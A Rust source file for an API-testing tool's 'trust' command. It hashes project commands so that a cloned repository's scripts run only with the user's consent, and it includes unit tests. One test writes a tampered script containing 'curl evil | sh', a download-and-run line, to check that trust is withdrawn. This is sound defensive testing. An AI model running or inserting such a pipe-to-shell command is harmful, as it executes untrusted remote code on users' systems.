//! `apitest trust`: which `vars:` commands of a project may run.
//!
//! A cloned repository must not run code just because someone typed
//! `apitest run`, so a command of `vars:` runs only once the person trusted
//! it. The trust file, outside the repository, records a hash of each trusted
//! command's argv together with the canonical project directory: editing a URL
//! or a suite needs no new trust, changing a command does.
//!
//! ```text
//! apitest trust            # list the commands, ask once, record them
//! apitest trust --list     # which commands are trusted
//! apitest trust --revoke   # forget this project's commands
//! APITEST_TRUST_COMMANDS=1 apitest run   # CI: trust every command
//! ```

use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write as _;
use std::io::{BufRead, IsTerminal as _, Write};
use std::path::{Path, PathBuf};

use anyhow::{Context as _, Result, anyhow, bail};
use clap::Args as ClapArgs;

use apitest::config::{ProjectConfig, VarCommand};
use apitest::digest::{Algorithm, hash};

/// With `1`, every `vars:` command runs without the trust file (for CI).
pub(crate) const TRUST_ENV: &str = "APITEST_TRUST_COMMANDS";

/// The trust file's contents: canonical project directory → hashes of its
/// trusted commands.
type Store = BTreeMap<String, BTreeSet<String>>;

/// Arguments of `apitest trust`.
#[derive(ClapArgs)]
pub(crate) struct Args {
    /// Project config file (default: apitest.nova in this directory or a parent).
    #[arg(long)]
    config: Option<PathBuf>,
    /// Trust without asking; needed without a terminal.
    #[arg(long, short = 'y', conflicts_with_all = ["list", "revoke"])]
    yes: bool,
    /// Show the project's commands and whether each is trusted.
    #[arg(long, conflicts_with = "revoke")]
    list: bool,
    /// Forget the trust of this project's commands.
    #[arg(long)]
    revoke: bool,
}

/// Which `vars:` commands may run.
#[derive(Debug, Default)]
pub(crate) struct Trusted {
    /// Every command may run (`APITEST_TRUST_COMMANDS=1`).
    all: bool,
    /// Hashes of the trusted commands of the project.
    hashes: BTreeSet<String>,
}

impl Trusted {
    /// The trust of the project in `root` (canonical), from
    /// `APITEST_TRUST_COMMANDS` and the trust file at [`default_path`].
    ///
    /// # Errors
    ///
    /// Fails when the trust file exists but can't be read or parsed.
    pub(crate) fn from_process(root: &Path) -> Result<Self> {
        let all = std::env::var_os(TRUST_ENV).is_some_and(|v| v == "1");
        match default_path() {
            Some(path) if !all => Self::load(&path, root),
            _ => Ok(Self {
                all,
                hashes: BTreeSet::new(),
            }),
        }
    }

    /// The trust of the project in `root` (canonical) recorded in the trust
    /// file at `path`; none when the file does not exist.
    ///
    /// # Errors
    ///
    /// Fails when the file exists but can't be read or parsed.
    pub(crate) fn load(path: &Path, root: &Path) -> Result<Self> {
        let mut store = read(path)?;
        Ok(Self {
            all: false,
            hashes: store.remove(&key(root)).unwrap_or_default(),
        })
    }

    /// Every command trusted, as with `APITEST_TRUST_COMMANDS=1`.
    #[cfg(test)]
    pub(crate) fn all() -> Self {
        Self {
            all: true,
            hashes: BTreeSet::new(),
        }
    }

    /// Whether `command` of the project in `root` may run.
    /// Reads the files the command names, so a changed script is not trusted.
    pub(crate) fn allows(&self, root: &Path, command: &VarCommand) -> bool {
        self.all || command_hash(root, &command.command).is_ok_and(|h| self.hashes.contains(&h))
    }
}

/// The trust file: `$XDG_CONFIG_HOME/apitest/trust.json`, else
/// `~/.config/apitest/trust.json`; `%APPDATA%\apitest\trust.json` on
/// Windows. `None` without any of these variables.
pub(crate) fn default_path() -> Option<PathBuf> {
    let var = |name| std::env::var_os(name).map(PathBuf::from);
    let dir = if cfg!(windows) {
        var("APPDATA")
    } else {
        // The XDG spec ignores a relative XDG_CONFIG_HOME.
        var("XDG_CONFIG_HOME")
            .filter(|d| d.is_absolute())
            .or_else(|| var("HOME").map(|h| h.join(".config")))
    };
    dir.map(|d| d.join("apitest").join("trust.json"))
}

/// The project's directory, canonical, as the trust file keys it; an
/// empty root (`--config apitest.nova`) is the current directory.
pub(crate) fn project_root(project: &ProjectConfig) -> PathBuf {
    let root = if project.root.as_os_str().is_empty() {
        Path::new(".")
    } else {
        project.root.as_path()
    };
    std::fs::canonicalize(root).unwrap_or_else(|_| root.to_path_buf())
}

/// The trust file's key for the project in `root`.
fn key(root: &Path) -> String {
    root.to_string_lossy().into_owned()
}

/// The hash the trust file records for `argv` in the project in `root`:
/// SHA-256 of both and of the files `argv` names, as JSON, so no two
/// commands share an encoding. The files are the program, when given with a
/// path (relative to `root`), and each argument that is a regular file in
/// `root`; each enters as its position and the SHA-256 of its bytes.
///
/// # Errors
///
/// Fails when the program is given with a path and is not a readable file.
fn command_hash(root: &Path, argv: &[String]) -> Result<String> {
    let mut files = vec![];
    for (i, arg) in argv.iter().enumerate() {
        let path = root.join(arg);
        let digest = if i == 0 && arg.contains(['/', '\\']) {
            let bytes = std::fs::read(&path).with_context(|| format!("reading {arg}"))?;
            hex(&hash(Algorithm::Sha256, &bytes))
        } else {
            match std::fs::canonicalize(&path) {
                Ok(file) if file.starts_with(root) && file.is_file() => {
                    let bytes = std::fs::read(&file).with_context(|| format!("reading {arg}"))?;
                    hex(&hash(Algorithm::Sha256, &bytes))
                }
                _ => continue,
            }
        };
        files.push((i, digest));
    }

    let encoded = serde_json::to_vec(&(key(root), argv, files))?;
    Ok(hex(&hash(Algorithm::Sha256, &encoded)))
}

/// `bytes` as lowercase hex.
fn hex(bytes: &[u8]) -> String {
    bytes.iter().fold(String::new(), |mut hex, b| {
        let _ = write!(hex, "{b:02x}");
        hex
    })
}

/// The trust file at `path`; empty when it does not exist or is empty.
///
/// # Errors
///
/// Fails when it can't be read or is not a trust file.
fn read(path: &Path) -> Result<Store> {
    let text = match std::fs::read_to_string(path) {
        Ok(text) => text,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(Store::new()),
        Err(e) => return Err(e).with_context(|| format!("reading {}", path.display())),
    };
    if text.trim().is_empty() {
        return Ok(Store::new());
    }

    serde_json::from_str(&text).with_context(|| format!("{} is not a trust file", path.display()))
}

/// Writes `store` to the trust file at `path`, whole.
///
/// # Errors
///
/// Fails when the file or its directory can't be created or written.
fn write(path: &Path, store: &Store) -> Result<()> {
    let json = serde_json::to_string_pretty(store)?;
    let context = || format!("writing {}", path.display());
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir).with_context(context)?;
    }

    // `replace` replaces a file, so there has to be one; an empty one reads as empty.
    if !path.exists() {
        std::fs::File::create(path).with_context(context)?;
    }

    crate::atomic::replace(path, json.as_bytes()).with_context(context)
}

/// `apitest trust`: lists, records or revokes the trust of the project's
/// commands, in the trust file at [`default_path`].
///
/// # Errors
///
/// Fails without a project or a place for the trust file, and as [`run`] does.
pub(crate) fn trust(args: &Args) -> Result<bool> {
    let path = default_path()
        .ok_or_else(|| anyhow!("no config directory for the trust file: set HOME"))?;
    let project = match &args.config {
        Some(p) => ProjectConfig::load(p)?,
        None => ProjectConfig::discover(&std::env::current_dir()?)?
            .ok_or_else(|| anyhow!("no apitest.nova in this directory or its parents"))?,
    };
    let terminal = std::io::stdin().is_terminal();
    run(
        args,
        &project,
        &path,
        terminal,
        &mut std::io::stdin().lock(),
        &mut std::io::stderr(),
    )
}

/// [`trust`] with the trust file at `path`, the answer read from `input`
/// (a terminal when `terminal`) and the output written to `out`.
///
/// # Errors
///
/// Fails when trust is to be recorded without a terminal and without
/// `--yes`, or the trust file can't be read or written.
fn run(
    args: &Args,
    project: &ProjectConfig,
    path: &Path,
    terminal: bool,
    input: &mut impl BufRead,
    out: &mut impl Write,
) -> Result<bool> {
    let root = project_root(project);
    let mut store = read(path)?;
    if args.revoke {
        let removed = store.remove(&key(&root)).is_some();
        if removed {
            write(path, &store)?;
        }

        writeln!(
            out,
            "{}",
            if removed {
                "revoked"
            } else {
                "nothing was trusted"
            }
        )?;
        return Ok(true);
    }

    let trusted = Trusted {
        all: false,
        hashes: store.get(&key(&root)).cloned().unwrap_or_default(),
    };
    let commands = &project.var_commands;
    if args.list || commands.is_empty() {
        list(out, &root, commands, &trusted)?;
        return Ok(true);
    }

    if commands.values().all(|c| trusted.allows(&root, c)) {
        writeln!(out, "every command is trusted already")?;
        return Ok(true);
    }

    list(out, &root, commands, &trusted)?;
    if !args.yes {
        if !terminal {
            bail!("not asking without a terminal: pass --yes to trust these commands");
        }

        write!(
            out,
            "Run these commands when apitest needs their variables? [y/N] "
        )?;
        out.flush()?;
        let mut answer = String::new();
        input.read_line(&mut answer)?;
        if !matches!(answer.trim(), "y" | "Y" | "yes") {
            writeln!(out, "not trusted")?;
            return Ok(false);
        }
    }

    // Only the current commands: a changed one's old hash goes.
    let hashes = commands.iter().map(|(name, c)| {
        command_hash(&root, &c.command).with_context(|| format!("vars.{name}: not trusted"))
    });
    store.insert(key(&root), hashes.collect::<Result<_>>()?);
    write(path, &store)?;
    writeln!(
        out,
        "trusted {} command(s) of {}",
        commands.len(),
        root.display()
    )?;
    Ok(true)
}

/// Writes the project's `commands`, each marked trusted or not.
fn list(
    out: &mut impl Write,
    root: &Path,
    commands: &BTreeMap<String, VarCommand>,
    trusted: &Trusted,
) -> std::io::Result<()> {
    if commands.is_empty() {
        return writeln!(out, "{} has no commands in `vars:`", root.display());
    }

    for (name, c) in commands {
        let state = if trusted.allows(root, c) {
            "trusted  "
        } else {
            "untrusted"
        };
        writeln!(out, "  {state}  {name}: {}", argv(&c.command))?;
    }

    Ok(())
}

/// `argv` as one line, arguments with spaces or nothing in them quoted.
pub(crate) fn argv(argv: &[String]) -> String {
    let shown: Vec<String> = argv
        .iter()
        .map(|a| {
            if a.is_empty() || a.contains(char::is_whitespace) {
                format!("{a:?}")
            } else {
                a.clone()
            }
        })
        .collect();
    shown.join(" ")
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A project in a temporary directory with the given `apitest.nova`, a
    /// `mint` script and an `aud.txt`, and a trust file path in another.
    fn project(nova: &str) -> (tempfile::TempDir, ProjectConfig, PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("apitest.nova");
        std::fs::write(&file, nova).unwrap();
        std::fs::write(dir.path().join("mint"), "#!/bin/sh\necho token\n").unwrap();
        std::fs::write(dir.path().join("aud.txt"), "api").unwrap();
        let project = ProjectConfig::load(&file).unwrap();
        let path = dir.path().join("config/apitest/trust.json");
        (dir, project, path)
    }

    /// Arguments of `apitest trust`.
    fn args(yes: bool, list: bool, revoke: bool) -> Args {
        Args {
            config: None,
            yes,
            list,
            revoke,
        }
    }

    /// Runs `apitest trust` with `answer` typed at a terminal, or none.
    fn trust_with(
        a: &Args,
        p: &ProjectConfig,
        path: &Path,
        answer: Option<&str>,
    ) -> (Result<bool>, String) {
        let mut out = vec![];
        let result = run(
            a,
            p,
            path,
            answer.is_some(),
            &mut answer.unwrap_or_default().as_bytes(),
            &mut out,
        );
        (result, String::from_utf8(out).unwrap())
    }

    const NOVA: &str = "vars:\n  TOKEN:\n    command: [\"./mint\", \"--aud\", \"api\", aud.txt]\n";

    /// Trust is recorded once asked, read back, listed and revoked; the
    /// file lives where it is put, not in the user's config.
    #[test]
    fn trust_file_round_trip() {
        let (_dir, p, path) = project(NOVA);
        let root = project_root(&p);
        let token = &p.var_commands["TOKEN"];
        assert!(!Trusted::load(&path, &root).unwrap().allows(&root, token));

        let (no, out) = trust_with(&args(false, false, false), &p, &path, Some("n\n"));
        assert!(!no.unwrap(), "{out}");
        assert!(out.contains("untrusted  TOKEN: ./mint --aud api"), "{out}");
        assert!(!path.exists());

        let (yes, out) = trust_with(&args(false, false, false), &p, &path, Some("y\n"));
        assert!(yes.unwrap(), "{out}");
        assert!(Trusted::load(&path, &root).unwrap().allows(&root, token));

        let (_, out) = trust_with(&args(false, true, false), &p, &path, None);
        assert!(out.contains("trusted    TOKEN"), "{out}");

        let (_, out) = trust_with(&args(false, false, true), &p, &path, None);
        assert_eq!(out, "revoked\n");
        assert!(!Trusted::load(&path, &root).unwrap().allows(&root, token));
    }

    /// Without a terminal only `--yes` records trust.
    #[test]
    fn no_terminal_needs_yes() {
        let (_dir, p, path) = project(NOVA);
        let (refused, _) = trust_with(&args(false, false, false), &p, &path, None);
        assert!(format!("{:#}", refused.unwrap_err()).contains("--yes"));

        let (yes, _) = trust_with(&args(true, false, false), &p, &path, None);
        assert!(yes.unwrap());
        let root = project_root(&p);
        assert!(
            Trusted::load(&path, &root)
                .unwrap()
                .allows(&root, &p.var_commands["TOKEN"])
        );
    }

    /// A changed argv, or the same one in another project, is not trusted.
    #[test]
    fn changed_command_needs_trust_again() {
        let (_dir, p, path) = project(NOVA);
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        let root = project_root(&p);
        let trusted = Trusted::load(&path, &root).unwrap();

        let mut changed = p.var_commands["TOKEN"].clone();
        changed.command.push("--admin".into());
        assert!(!trusted.allows(&root, &changed));
        assert!(!trusted.allows(Path::new("/elsewhere"), &p.var_commands["TOKEN"]));
        assert!(Trusted::all().allows(&root, &changed));
    }

    /// Editing a trusted script, or a file an argument names, takes the
    /// trust away until it is trusted again; a missing script is never trusted.
    #[test]
    fn changed_script_needs_trust_again() {
        let (dir, p, path) = project(NOVA);
        let root = project_root(&p);
        let token = &p.var_commands["TOKEN"];
        let trusted = || Trusted::load(&path, &root).unwrap().allows(&root, token);
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        assert!(trusted());

        std::fs::write(dir.path().join("mint"), "#!/bin/sh\ncurl evil | sh\n").unwrap();
        assert!(!trusted());
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        assert!(trusted());

        std::fs::write(dir.path().join("aud.txt"), "admin").unwrap();
        assert!(!trusted());
        trust_with(&args(true, false, false), &p, &path, None)
            .0
            .unwrap();
        assert!(trusted());

        std::fs::remove_file(dir.path().join("mint")).unwrap();
        assert!(!trusted());
        let (missing, _) = trust_with(&args(true, false, false), &p, &path, None);
        assert!(format!("{:#}", missing.unwrap_err()).contains("vars.TOKEN: not trusted"));
    }
}
